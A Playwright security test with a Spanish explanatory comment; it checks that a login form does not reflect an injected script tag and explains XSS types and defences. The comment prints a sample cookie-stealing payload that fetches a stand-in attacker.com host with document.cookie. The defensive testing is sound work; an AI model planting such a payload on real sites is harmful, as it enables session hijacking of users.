import { test, expect } from '@playwright/test';

test('XSS Injection protection', async ({ page }) => {

  await page.goto('/');

  const payload = "<script>alert('xss')</script>";

  await page.fill('input[name="account"]', payload);
  await page.fill('input[name="pin"]', payload);

  await page.click('button[type="submit"]');

  const content = await page.content();

  expect(content).not.toContain(payload);

});













/*
Documentación:

La clase xss-injection.spec.ts pertenece a la capa de Security Testing (OWASP) del framework y está diseñada para detectar
vulnerabilidades de Cross-Site Scripting (XSS) en el formulario de login de la aplicación.

Qué vulnerabilidad OWASP valida?
Este test protege contra:

OWASP Top 10 A03: Injection
Más específicamente:
Cross-Site Scripting (XSS)
XSS es uno de los ataques web más comunes.




Qué es un ataque XSS?
Un ataque XSS ocurre cuando una aplicación muestra datos del usuario sin sanitizarlos, permitiendo ejecutar JavaScript malicioso en el navegador de otra persona.

Ejemplo de payload:

<script>alert('xss')</script>
Si la aplicación lo renderiza en la página, el navegador ejecuta ese script.
Un atacante podría robar:

cookies
session tokens
datos del usuario




Qué hace exactamente el test?
Código:

import { test, expect } from '@playwright/test';
test('XSS Injection protection', async ({ page }) => {
  await page.goto('/');
  const payload = "<script>alert('xss')</script>";
  await page.fill('input[name="account"]', payload);
  await page.fill('input[name="pin"]', payload);
  await page.click('button[type="submit"]');
  const content = await page.content();
  expect(content).not.toContain(payload);
});

Este test simula un atacante que intenta inyectar JavaScript en el formulario.





Paso 1 — Abrir la aplicación
await page.goto('/');
Playwright abre la aplicación usando el baseURL definido en tu configuración.

Por ejemplo:
https://demo.applitools.com




Paso 2 — Crear el payload malicioso
const payload = "<script>alert('xss')</script>";
Este es un script JavaScript malicioso.
Si el sistema es vulnerable, el navegador ejecutaría:
alert('xss')





Paso 3 — Inyectar el payload en los inputs
await page.fill('input[name="account"]', payload);
await page.fill('input[name="pin"]', payload);

El test introduce el código malicioso en los campos:

account
pin

Esto simula un usuario malicioso.





Paso 4 — Enviar el formulario
await page.click('button[type="submit"]');
El formulario se envía al backend.
Si la aplicación es vulnerable, podría:

guardar el script
mostrarlo en pantalla
ejecutarlo en el navegador




Paso 5 — Obtener el HTML de la página
const content = await page.content();
Esto devuelve todo el HTML renderizado de la página.
Ejemplo:

<html>
<body>
...
</body>
</html>





Paso 6 — Verificar que el script no esté presente
expect(content).not.toContain(payload);
Esto valida que el HTML NO contenga el script inyectado.
Si el script aparece en la página:
<script>alert('xss')</script>
entonces el sistema es vulnerable a XSS.
El test fallará.






Qué detecta realmente este test?
Este test detecta si la aplicación:

✔ sanitiza input del usuario
✔ escapa HTML
✔ filtra scripts maliciosos
Si no lo hace, el script podría ejecutarse.






Tipos de XSS que existen:
Tres tipos principales:

Stored XSS
Reflected XSS
DOM-based XSS

Tu test simula principalmente:
Reflected XSS

Porque el payload podría reflejarse en la respuesta.






Qué pasaría en un ataque real?
Un atacante podría inyectar algo como:

<script>
fetch("https://attacker.com?cookie=" + document.cookie)
</script>

Eso enviaría las cookies del usuario al atacante.






Cómo se previene XSS?
Las defensas comunes son:
Escapar HTML

Ejemplo:
<script>

se convierte en:

&lt;script&gt;
Validación de input

Bloquear etiquetas:

<script>
iframe
javascript:
Content Security Policy

Header:

Content-Security-Policy
Esto restringe scripts externos.






Por qué este test es importante?
XSS puede permitir:

robo de sesión
account takeover
robo de datos
phishing
malware injection

Muchos ataques reales comienzan con XSS.






✅ Conclusión

Tu clase xss-injection.spec.ts sirve para:
simular ataques Cross-Site Scripting
verificar que el sistema no renderice scripts maliciosos
validar protección contra XSS
cumplir recomendaciones del OWASP Top 10
*/